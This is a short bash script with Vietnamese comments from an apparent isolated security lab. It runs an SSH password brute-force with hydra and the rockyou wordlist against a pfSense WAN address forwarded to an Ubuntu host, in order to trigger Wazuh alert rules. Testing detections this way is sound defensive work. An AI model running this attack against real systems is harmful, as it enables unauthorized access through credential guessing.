#!/bin/bash
# Kịch bản 1 — SSH brute-force (chạy trên Kali Linux, phía WAN).
# Cổng 2222 trên WAN của pfSense được NAT về dịch vụ SSH của Ubuntu (192.168.10.20).
# Kết quả mong đợi trên Wazuh: rule 100200 (level 12), sau đó 100201 (level 14).
# Chỉ chạy trong lab cô lập.

TARGET="192.168.31.140"   # pfSense WAN
PORT="2222"
USER_NAME="sun"
WORDLIST="rockyou.txt"

hydra -l "$USER_NAME" -P "$WORDLIST" "ssh://$TARGET" -s "$PORT" -V
